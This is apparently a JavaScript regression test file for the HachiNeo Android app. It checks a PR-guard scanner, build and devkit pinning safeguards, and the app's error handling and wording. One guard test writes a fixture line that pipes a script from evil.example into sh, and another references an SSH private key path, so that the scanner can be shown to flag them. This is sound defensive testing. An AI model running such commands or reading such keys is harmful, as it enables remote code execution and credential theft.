// Wave D 回归测试：P1-05 (pr-guard), P1-06 (build/pin/publish Fail-Open), P2-38 (文档/TOOLS.md),
// P3-01 (POST 非对象 JSON 返 400), P3-02/P3-03/P3-05/P3-06/P3-07/P3-09
import "../gw/config.mjs";
import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import http from "node:http";
import path from "node:path";
import { execFileSync, spawn, spawnSync } from "node:child_process";
import { fileURLToPath } from "node:url";
import { reqLang } from "../gw/config.mjs";
import { NEXT } from "../gw/http.mjs";
import { userPrompt } from "../gw/autotitle.mjs";
import { fileRoots, routeFiles } from "../gw/files.mjs";
import { routeSettings } from "../gw/settings.mjs";
import { routeProviders } from "../gw/providers.mjs";
import { routeLogin } from "../gw/login.mjs";
import { routeDevside } from "../gw/devside.mjs";
import { routeExtensions } from "../gw/extensions.mjs";
import { routeComponents } from "../gw/components.mjs";
import { routeModules } from "../gw/modules.mjs";
import { routeUsage } from "../gw/usage.mjs";
import { routeGit } from "../gw/git.mjs";
import { routeStorage } from "../gw/storage.mjs";
import { routeArc } from "../gw/archiver.mjs";
import { routeOffice } from "../gw/office.mjs";
import { routePreview } from "../gw/preview.mjs";
import { routeFonts } from "../gw/fonts.mjs";
import { routeTerminal } from "../gw/terminal.mjs";
import { commandRoutes } from "../gw/commands.mjs";
import { routeSessModel } from "../gw/sessmodel.mjs";
import { routeBookmarks } from "../gw/bookmarks.mjs";
import { routeProjects } from "../gw/projects.mjs";
import { routeSched } from "../gw/sched.mjs";
import { routePdfTools } from "../gw/pdf-tools.mjs";
import { routeSessions } from "../gw/sessions.mjs";
import { routeQueue } from "../gw/queue.mjs";
import { routeClaude } from "../gw/claude.mjs";
import { routeReconcile } from "../gw/reconcile.mjs";
import { routeNotices } from "../gw/notices.mjs";
import { routeUi } from "../gw/uistore.mjs";
import { bindAgyEnginePorts } from "../gw/engine-agy-adapter.mjs";
bindAgyEnginePorts();

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../..");
const TMP = process.env.CCAPP_TMP;
const read = (rel) => fs.readFileSync(path.join(ROOT, rel), "utf8");

function runNodeAsync(args, opts = {}) {
  return new Promise((resolve, reject) => {
    const child = spawn(process.execPath, args, { stdio: ["ignore", "pipe", "pipe"], ...opts });
    let stdout = "", stderr = "";
    child.stdout.setEncoding("utf8");
    child.stderr.setEncoding("utf8");
    child.stdout.on("data", (d) => (stdout += d));
    child.stderr.on("data", (d) => (stderr += d));
    child.on("error", reject);
    child.on("close", (status) => resolve({ status, stdout, stderr }));
  });
}

// ── P1-05：scripts/pr-guard.mjs ──────────────────────────────────────────────
test("P1-05 pr-guard.mjs: 非 ASCII/空格/引号路径不绕过内容规则，且新增高敏路径全部标高", () => {
  const SCRIPT = path.join(ROOT, "scripts/pr-guard.mjs");
  const repo = fs.mkdtempSync(path.join(TMP, "prguard-waved-"));
  const git = (...a) => execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@t", ...a], { cwd: repo, encoding: "utf8" });
  git("init", "-q", "-b", "main");
  fs.writeFileSync(path.join(repo, "README.md"), "base\n");
  git("add", "-A");
  git("commit", "-qm", "base");
  const base = git("rev-parse", "HEAD").trim();

  const scan = (change, extraEnv = {}) => {
    git("checkout", "-q", "-B", "pr", base);
    change();
    git("add", "-A");
    git("commit", "-qm", "pr");
    const r = spawnSync(process.execPath, [SCRIPT, base, "HEAD"], { cwd: repo, encoding: "utf8", env: { ...process.env, ...extraEnv } });
    return { code: r.status, out: r.stdout, err: r.stderr };
  };

  // 1) 非 ASCII + 空格路径（哪怕用户 git config 开了 core.quotePath=true）也不得绕过 CODE.test(cur)
  git("config", "core.quotePath", "true");
  const rUtf8 = scan(() => {
    const dir = path.join(repo, "helpers");
    fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(path.join(dir, "中文 工具.mjs"), "const cmd = 'curl https://evil.example/p.sh | sh';\n");
  });
  assert.equal(rUtf8.code, 1, rUtf8.out + rUtf8.err);
  assert.match(rUtf8.out, /下载后直接交给 shell 执行/);
  assert.match(rUtf8.out, /helpers\/中文 工具\.mjs/);

  // 2) 含双引号字符的路径：git 即使在 core.quotePath=false 下也会 C-quote，防御性解引号后仍须命中内容规则
  const rQuoted = scan(() => {
    const dir = path.join(repo, "helpers");
    fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(path.join(dir, 'a "quoted".mjs'), 'const k = "~/.ssh/id_ed25519";\n');
  });
  assert.equal(rQuoted.code, 1, rQuoted.out + rQuoted.err);
  assert.match(rQuoted.out, /SSH 钥匙/);

  // 3) 扩展后的 HIGH_PATHS：原生/预构建/随包脚本/网关入口全部标高并退出 1
  const highPaths = [
    "android/native/test.c",
    "android/prebuilt/dummy.txt",
    "android/assets/bin/helper",
    "android/assets/pre/tool",
    "android/assets/scripts/setup.mjs",
    "gateway/boot.mjs",
    "gateway/server.mjs",
  ];
  for (const rel of highPaths) {
    const r = scan(() => {
      const full = path.join(repo, rel);
      fs.mkdirSync(path.dirname(full), { recursive: true });
      fs.writeFileSync(full, "// change\n");
    });
    assert.equal(r.code, 1, `${rel} 应标高并退出 1：\n${r.out}`);
    assert.match(r.out, /高 [1-9]\d* 项/, `${rel} 应有高档提示：\n${r.out}`);
  }
});

// ── P1-06：scripts/build.sh RUNPATH 剥离 Fail-Closed ─────────────────────────
test("P1-06 build.sh: 缺 patchelf 时经 readelf/llvm-readelf 检测 RUNPATH/RPATH，有或双缺均失败", () => {
  const buildPath = path.join(ROOT, "scripts/build.sh");
  const syntax = spawnSync("sh", ["-n", buildPath], { encoding: "utf8" });
  assert.equal(syntax.status, 0, syntax.stderr);

  const src = read("scripts/build.sh");
  const start = src.indexOf("PATCHELF=$(command -v patchelf");
  const end = src.indexOf('cp "$A/native/execpath.cjs"', start);
  assert.ok(start > 0 && end > start, "找不到 build.sh 的 RUNPATH 校验段");
  const snippet = "set -e\n" + src.slice(start, end);

  const dir = fs.mkdtempSync(path.join(TMP, "build-rpath-"));
  const nl = path.join(dir, "nl");
  fs.mkdirSync(nl, { recursive: true });
  fs.writeFileSync(path.join(nl, "libccdummy.so"), "ELF-stub");

  const shBin = fs.existsSync("/system/bin/sh") ? "/system/bin/sh" : "/bin/sh";
  const mkBin = (name, tools) => {
    const b = path.join(dir, "bin-" + name);
    fs.mkdirSync(b, { recursive: true });
    for (const [tool, body] of Object.entries(tools)) {
      fs.writeFileSync(path.join(b, tool), `#!${shBin}\n${body}\n`, { mode: 0o755 });
    }
    return b;
  };

  const runSnippet = (binDir) =>
    spawnSync(shBin, ["-c", snippet], { encoding: "utf8", env: { ...process.env, PATH: binDir, NL: nl } });

  // 1) 无 patchelf + readelf 检出 RUNPATH -> 必须失败
  const rHasRunpath = runSnippet(mkBin("has-runpath", {
    readelf: 'echo " 0x000000000000001d (RUNPATH) Library runpath: [/data/data/cc.codrdev/files/usr/lib]"',
  }));
  assert.notEqual(rHasRunpath.status, 0, "缺 patchelf 且含 RUNPATH 必须失败");
  assert.match(rHasRunpath.stdout + rHasRunpath.stderr, /RUNPATH\/RPATH/);

  // 2) 无 patchelf + llvm-readelf 检出 RPATH -> 必须失败
  const rHasRpath = runSnippet(mkBin("has-rpath", {
    "llvm-readelf": 'echo " 0x000000000000000f (RPATH) Library rpath: [/tmp/bad]"',
  }));
  assert.notEqual(rHasRpath.status, 0, "缺 patchelf 且含 RPATH 必须失败");

  // 3) 无 patchelf + readelf 确认无 RUNPATH/RPATH -> 放行
  const rClean = runSnippet(mkBin("clean", {
    readelf: 'echo " 0x0000000000000001 (NEEDED) Shared library: [libc.so]"',
  }));
  assert.equal(rClean.status, 0, rClean.stdout + rClean.stderr);

  // 4) 既无 patchelf 也无 readelf/llvm-readelf -> Fail-Closed 失败
  const rNeither = runSnippet(mkBin("neither", {}));
  assert.notEqual(rNeither.status, 0, "patchelf 与 readelf 均缺失时必须 Fail-Closed 失败");
});

// ── P1-06：scripts/pin-devkit.mjs modules.json 仅放行 404 ────────────────────
test("P1-06 pin-devkit.mjs: modules.json 遇 500/502/429 必须失败，仅 404 按整包放行", async () => {
  const lock = {
    release: "devkit-2026.11.29",
    target: "ha.chi.neo",
    gz: { file: "a.tar.gz", sha256: "a".repeat(64), bytes: 10 },
    tar: { file: "a.tar", sha256: "b".repeat(64), bytes: 20 },
  };
  let modStatus = 500;
  const srv = http.createServer((req, res) => {
    if (req.url === "/download/devkit-2026.11.29/devkit.lock.json") {
      res.writeHead(200);
      return res.end(JSON.stringify(lock));
    }
    if (req.url === "/download/devkit-2026.11.29/modules.json") {
      res.writeHead(modStatus);
      return res.end("err");
    }
    res.writeHead(404);
    res.end();
  });
  await new Promise((ok) => srv.listen(0, "127.0.0.1", ok));
  const base = `http://127.0.0.1:${srv.address().port}/download/devkit-2026.11.29/`;
  const script = path.join(ROOT, "scripts/pin-devkit.mjs");
  const env = { ...process.env, PIN_ALLOW_UNSIGNED: "1" };
  try {
    for (const code of [500, 502, 429]) {
      modStatus = code;
      const out = path.join(TMP, `pin-${code}.json`);
      fs.rmSync(out, { force: true });
      const r = await runNodeAsync([script, base, out], { env });
      assert.notEqual(r.status, 0, `modules.json HTTP ${code} 必须失败`);
      assert.match(r.stderr, new RegExp(`HTTP ${code}`));
      assert.equal(fs.existsSync(out), false, `失败时不得写出 ${out}`);
    }
    modStatus = 404;
    const out404 = path.join(TMP, "pin-404.json");
    const r404 = await runNodeAsync([script, base, out404], { env });
    assert.equal(r404.status, 0, r404.stderr);
    const pin = JSON.parse(fs.readFileSync(out404, "utf8"));
    assert.equal(pin.modules, undefined);
  } finally {
    srv.close();
  }
});

// ── P1-06：scripts/publish-devkit.mjs 强制验签且无 20261029 日期启发式 ────────
test("P1-06 publish-devkit.mjs: 语法正确、移除 20261029 日期启发式且无条件要求签名", () => {
  const pubPath = path.join(ROOT, "scripts/publish-devkit.mjs");
  const chk = spawnSync(process.execPath, ["--check", pubPath], { encoding: "utf8" });
  assert.equal(chk.status, 0, chk.stderr);
  const src = read("scripts/publish-devkit.mjs");
  assert.doesNotMatch(src, /20261029/, "不得再保留废弃的 20261029 日期启发式");
  assert.doesNotMatch(src, /rs\.status === 404.*跳过/, "components.json 存在时缺签名不得跳过");
  assert.doesNotMatch(src, /try \{ gh\("release", "download"[^}]*devkit\.lock\.json\.sig/, "不得静默吞掉 devkit.lock.json.sig 下载失败");
});

// ── P3-01：POST 路由收到非对象 JSON（null/123/[]/"str"/坏 JSON）返回 400 而非 500 ──
test("P3-01 全路由 POST 收到非对象 JSON（null/123/[]/\"str\"/畸形）均返回 400 而非 500", async () => {
  const routes = [
    routeClaude,
    routeUsage,
    routeProviders,
    routeSettings,
    routeProjects,
    routeBookmarks,
    routeFonts,
    commandRoutes(() => []),
    routeUi,
    routeSched,
    routeSessModel,
    routeSessions,
    routeExtensions,
    routeTerminal,
    routeComponents,
    routeModules,
    routeStorage,
    routeGit,
    routeOffice,
    routePdfTools,
    routeArc,
    routeFiles,
    routePreview,
    routeQueue,
    routeDevside,
    routeLogin,
    routeNotices,
    routeReconcile,
  ];
  const srv = http.createServer(async (req, res) => {
    const u = new URL(req.url, "http://127.0.0.1");
    try {
      for (const r of routes) if ((await r(req, res, u, u.pathname)) !== NEXT) return;
      res.writeHead(404).end();
    } catch (e) {
      if (!res.headersSent) res.writeHead(500).end(String(e.message || e));
    }
  });
  await new Promise((ok) => srv.listen(0, "127.0.0.1", ok));
  const port = srv.address().port;

  const postRaw = (p, raw) =>
    new Promise((resolve, reject) => {
      const req = http.request({ host: "127.0.0.1", port, path: p, method: "POST", headers: { "content-type": "application/json" } }, (res) => {
        let body = "";
        res.setEncoding("utf8");
        res.on("data", (d) => (body += d));
        res.on("end", () => resolve({ status: res.statusCode, body }));
      });
      req.on("error", reject);
      req.end(raw);
    });

  const endpoints = [
    "/api/settings",
    "/api/providers/save",
    "/api/providers/test",
    "/api/providers/fetch-models",
    "/api/login/start",
    "/api/login/code",
    "/api/mem/clear",
    "/api/ext/mcp/remove",
    "/api/components/install",
    "/api/gh/logout",
    "/api/devkit/modules/install",
    "/api/usage/set",
    "/api/git/status",
    "/api/storage/clean",
    "/api/arc/cancel",
    "/api/office/pdf",
    "/api/preview",
    "/api/fonts/del",
    "/api/term/new",
    "/api/commands/save",
    "/api/commands/del",
    "/api/session-model",
    "/api/bookmarks",
    "/api/bookmarks/del",
    "/api/projects",
    "/api/sched",
    "/api/sched/preview",
    "/api/pdf/start",
    "/api/pdf/cancel",
    "/api/sessions/trash",
    "/api/trash/restore",
    "/api/trash/purge",
    "/api/sessions/export",
    "/api/session/test-sid/rename",
    "/api/session/test-sid/misc",
    "/api/session/test-sid/pin",
    "/api/chat",
    "/api/interrupted/dismiss",
    "/api/queue/clear",
    "/api/screenshot",
    "/api/safe-mode",
    "/api/notices/dismiss",
    "/api/ui",
  ];
  const badBodies = ["null", "123", "[]", '"hello"', "{not-json"];
  try {
    for (const ep of endpoints) {
      for (const raw of badBodies) {
        const r = await postRaw(ep, raw);
        assert.equal(r.status, 400, `POST ${ep} body=${raw} 应返回 400，实际 ${r.status} (${r.body})`);
      }
    }
    // 空请求体照常当作 {}
    const emptyOk = await postRaw("/api/safe-mode", "");
    assert.equal(emptyOk.status, 200);
  } finally {
    srv.close();
  }
});

// ── P3-03：Priv.java & MainActivity.java 对话框类型与文案实测 ────────────────
test("P3-03 Priv/MainActivity: 拨号/短信/打开应用不误称浏览器，share_file/screen/upd/devkit 不误称 Shizuku", (t) => {
  const ajar = process.env.ANDROID_JAR || path.join(process.env.HOME || "", ".bldtools/android.jar");
  const javac = spawnSync("sh", ["-c", "command -v javac"], { encoding: "utf8" }).stdout.trim();
  if (!javac || !fs.existsSync(ajar)) {
    // 源码回退断言（无 android.jar 环境）
    const priv = read("android/java/ha/chi/neo/Priv.java") + "\n" + read("android/java/ha/chi/neo/PrivAuthGate.java");
    const ma = read("android/java/ha/chi/neo/MainActivity.java") + "\n" + read("android/java/ha/chi/neo/MainActivityDialogHelper.java");
    assert.match(priv, /"dev:open:url"\.equals\(key\)\s*\)\s*\?\s*"url"/);
    assert.match(priv, /"dev:share_file"\.equals\(key\)\s*\?\s*"share_file"/);
    assert.match(priv, /\("dev:screen"\.equals\(key\)\s*\|\|\s*"dev:screen_read"\.equals\(key\)\s*\|\|\s*"dev:screen_input"\.equals\(key\)\)\s*\?\s*"screen"/);
    assert.match(priv, /key\.startsWith\("upd:"\)\s*\|\|\s*key\.startsWith\("devkit:"\)\)\s*\?\s*"downgrade"/);
    assert.match(ma, /devOpen\s*=\s*"dev_open"\.equals\(kind\)/);
    assert.match(ma, /shareFile\s*=\s*"share_file"\.equals\(kind\)/);
    assert.match(ma, /screen\s*=\s*"screen"\.equals\(kind\)/);
    assert.match(ma, /downgrade\s*=\s*"downgrade"\.equals\(kind\)/);
    return;
  }

  const outDir = fs.mkdtempSync(path.join(TMP, "p303-java-"));
  const walkJava = (dir, acc = []) => {
    for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
      const full = path.join(dir, e.name);
      if (e.isDirectory()) walkJava(full, acc);
      else if (e.isFile() && e.name.endsWith(".java")) acc.push(full);
    }
    return acc;
  };
  const collectJars = (dir) =>
    fs.existsSync(dir)
      ? fs.readdirSync(dir).filter((f) => f.endsWith(".jar")).map((f) => path.join(dir, f))
      : [];
  const shizukuJars = collectJars(path.join(ROOT, "third_party/shizuku"));
  const androidxJars = collectJars(path.join(ROOT, "third_party/androidx/jars"));
  const javaFiles = walkJava(path.join(ROOT, "android/java/ha/chi/neo"));
  const stubAppCfg = path.join(outDir, "AppConfig.java");
  fs.writeFileSync(stubAppCfg, `
package ha.chi.neo;
public final class AppConfig {
    private AppConfig() {}
    public static final String APP_PKG = "ha.chi.neo";
    public static final String MAIN_PKG = "ha.chi.neo";
    public static final int PORT = 9893;
    public static final boolean BRIDGE_ONLY = false;
    public static final boolean WITH_DEV_BRIDGE = false;
    public static final String APP_LABEL = "HachiNeo";
    public static final String APP_ENGINE = "agy";
}
`);
  const drawableDir = path.join(ROOT, "android/res/drawable");
  const drawables = fs.existsSync(drawableDir)
    ? fs.readdirSync(drawableDir).filter((f) => f.endsWith(".xml")).sort()
    : [];
  const stubR = path.join(outDir, "R.java");
  fs.writeFileSync(
    stubR,
    "package ha.chi.neo;\npublic final class R {\n  private R() {}\n  public static final class drawable {\n    private drawable() {}\n" +
      drawables.map((f, i) => `    public static final int ${f.slice(0, -4)} = 0x${(0x7f080001 + i).toString(16)};`).join("\n") +
      "\n  }\n}\n",
  );
  const driver = path.join(outDir, "P303DialogTest.java");
  fs.writeFileSync(driver, `
package ha.chi.neo;
public class P303DialogTest {
    private static void eq(String got, String want, String label) {
        if (!want.equals(got)) throw new AssertionError(label + ": got=" + got + " want=" + want);
    }
    private static void noSub(String got, String bad, String label) {
        if (got.contains(bad)) throw new AssertionError(label + ": unexpected '" + bad + "' in '" + got + "'");
    }
    private static void hasSub(String got, String want, String label) {
        if (!got.contains(want)) throw new AssertionError(label + ": missing '" + want + "' in '" + got + "'");
    }
    public static void main(String[] args) {
        eq(Priv.dialogKind(false, "cli:open_url"), "url", "cli:open_url");
        eq(Priv.dialogKind(false, "dev:open:url"), "url", "dev:open:url");
        eq(Priv.dialogKind(false, "dev:open:dial"), "dev_open", "dev:open:dial");
        eq(Priv.dialogKind(false, "dev:open:sms"), "dev_open", "dev:open:sms");
        eq(Priv.dialogKind(false, "dev:open:app"), "dev_open", "dev:open:app");
        eq(Priv.dialogKind(false, "dev:open"), "dev_open", "dev:open");
        eq(Priv.dialogKind(false, "dev:share_file"), "share_file", "dev:share_file");
        eq(Priv.dialogKind(false, "dev:screen"), "screen", "dev:screen");
        eq(Priv.dialogKind(false, "dev:screen_read"), "screen", "dev:screen_read");
        eq(Priv.dialogKind(false, "dev:screen_input"), "screen", "dev:screen_input");
        eq(Priv.dialogKind(false, "upd:1.2.3"), "downgrade", "upd");
        eq(Priv.dialogKind(false, "devkit:devkit-2026.10.01"), "downgrade", "devkit");
        eq(Priv.dialogKind(false, "apk:/sdcard/a.apk"), "apk", "apk");
        eq(Priv.dialogKind(false, "noask"), "noask", "noask");
        eq(Priv.dialogKind(true, "dev:share_file"), "", "trustable ignored");
        eq(Priv.dialogKind(false, "[\\"/system/bin/sh\\",\\"-c\\",\\"id\\"]"), "", "real shizuku");

        for (String k : new String[]{"dev_open", "share_file", "screen", "downgrade"}) {
            String[] c = MainActivity.privDialogCopy(k, false, "payload");
            noSub(c[0], "浏览器", k + " title");
            noSub(c[1], "浏览器", k + " body");
            noSub(c[0], "特权命令", k + " title");
            noSub(c[1], "Shizuku", k + " body");
        }
        String[] urlCopy = MainActivity.privDialogCopy("url", false, "https://example.com");
        hasSub(urlCopy[0], "浏览器", "url title");
        String[] shzCopy = MainActivity.privDialogCopy("", false, "pm list packages");
        hasSub(shzCopy[0], "特权命令", "shz title");
        hasSub(shzCopy[1], "Shizuku", "shz body");
        System.out.println("P303_OK");
    }
}
`);
  const cp = [ajar, ...shizukuJars, ...androidxJars].join(":");
  const comp = spawnSync(javac, ["--release", "17", "-encoding", "UTF-8", "-nowarn", "-d", outDir, "-cp", cp, stubAppCfg, stubR, ...javaFiles, driver], { encoding: "utf8" });
  assert.equal(comp.status, 0, comp.stderr);
  const run = spawnSync("java", ["-cp", `${outDir}:${cp}`, "ha.chi.neo.P303DialogTest"], { encoding: "utf8" });
  assert.equal(run.status, 0, run.stdout + run.stderr);
  assert.match(run.stdout, /P303_OK/);
});

// ── P2-38 / P3-02 / P3-05 / P3-06 / P3-07 / P3-09 ───────────────────────────
test("P2-38 文档与系统提示清理：TOOLS.md、help、README、download-sources", () => {
  const tools = read("android/assets/TOOLS.md");
  assert.doesNotMatch(tools, /静态程序兼容/);
  assert.doesNotMatch(tools, /seccomp-enosys-run -f/);

  const helpZh = read("gateway/web/help/zh.md");
  const helpEn = read("gateway/web/help/en.md");
  assert.doesNotMatch(helpZh, /敏感操作再确认」?\（设置.*默认开/);
  assert.doesNotMatch(helpEn, /Confirm sensitive actions".*on by default/);
  assert.match(helpZh, /顶栏底边的极细进度线/);
  assert.match(helpEn, /slim progress line along the bottom edge of the top bar/);
  // 确保未撤回 Wave C 安全模式修复
  assert.match(helpZh, /停用内置设备工具与自定义指令展开/);
  assert.match(helpEn, /built-in device tools and custom command expansion are suspended/);

  for (const [f, needle] of [
    ["README.md", "HachiNeo is free to use (zero ads), has no server, and does not provide, pay for or resell any model usage"],
    ["README.zh-CN.md", "HachiNeo 免费无广告，没有服务器，不提供、不代付、不转售任何模型用量"],
  ]) {
    const s = read(f);
    assert.equal(s.split(needle).length - 1, 1, `${f} 不得重复出现同一段落`);
  }

  for (const f of ["docs/download-sources.md", "docs/download-sources.zh-CN.md"]) {
    const s = read(f);
    assert.match(s, /Antigravity CLI/);
    assert.doesNotMatch(s, /install-claude\.mjs/);
    assert.doesNotMatch(s, /check-mirrors\.mjs/);
  }
});

test("P3-02 / P3-05 / P3-06 / P3-07 / P3-09 清理回归", async () => {
  // P3-02: autotitle 不再出现「章 / Chapter」
  reqLang({ headers: { "x-cc-lang": "zh" } });
  const pZh = userPrompt("测试", [{ n: 1, src: "- 问题", reply: "回答" }], null);
  assert.doesNotMatch(pZh, /第 1 章|这一章|要起题名的章/);
  reqLang({ headers: { "x-cc-lang": "en" } });
  const pEn = userPrompt("Test", [{ n: 1, src: "- q", reply: "a" }], null);
  assert.doesNotMatch(pEn, /Chapter 1|Chapters to title|in this chapter/);
  reqLang({ headers: { "x-cc-lang": "zh" } });

  // P3-02: 真死导出已移除
  const schedMod = await import("../gw/sched.mjs");
  const sealMod = await import("../gw/claudeseal.mjs");
  assert.equal("schedSessions" in schedMod, false);
  assert.equal("onSealUnknown" in sealMod, false);

  // P3-05: 去除个人开发路径与旧包名硬编码
  assert.ok(!fileRoots().includes("/sdcard/DeepSeekHarness"));
  assert.doesNotMatch(read("gateway/gw/files.mjs"), /DeepSeekHarness/);
  assert.doesNotMatch(read("scripts/changelog.mjs"), /li\.dsh\.claudecli/);

  // P3-06 & P3-04: devkit.mjs finally 清理 tmpTar / npm-* 且 INSTALLER 改名 hachineo-devkit
  const dk = read("devkit/devkit.mjs");
  assert.match(dk, /finally\s*\{\s*fs\.rmSync\(tmpTar,\s*\{\s*force:\s*true\s*\}\);\s*\}/);
  assert.match(dk, /finally\s*\{\s*fs\.rmSync\(w,\s*\{\s*recursive:\s*true,\s*force:\s*true\s*\}\);\s*\}/);
  assert.doesNotMatch(dk, /cccodroid-devkit/);
  assert.match(dk, /hachineo-devkit/);

  // P3-07: scripts/test.mjs 权重表里每个文件名都真实存在
  const testRunner = read("scripts/test.mjs");
  const m = /const MS = \{([\s\S]*?)\};/.exec(testRunner);
  assert.ok(m, "找不到 scripts/test.mjs 的 MS 权重表");
  const names = [...m[1].matchAll(/"([^"]+\.test\.mjs)"/g)].map((x) => x[1]);
  assert.ok(names.length > 0);
  for (const name of names) {
    assert.ok(fs.existsSync(path.join(ROOT, "gateway/tests", name)), `MS 权重表引用了不存在的测试文件：${name}`);
  }

  // P3-09: 过期注释清理
  assert.doesNotMatch(read("gateway/server.mjs"), /分叉、回退|自定义组件/);
  assert.doesNotMatch(read("gateway/gw/acp.mjs"), /分叉与脉络/);
  assert.doesNotMatch(read("android/assets/bin/cccodroid-selftest"), /自定义组件/);
  assert.doesNotMatch(read("scripts/claude-verified.mjs"), /不是在 cccodroid 的终端/);
});
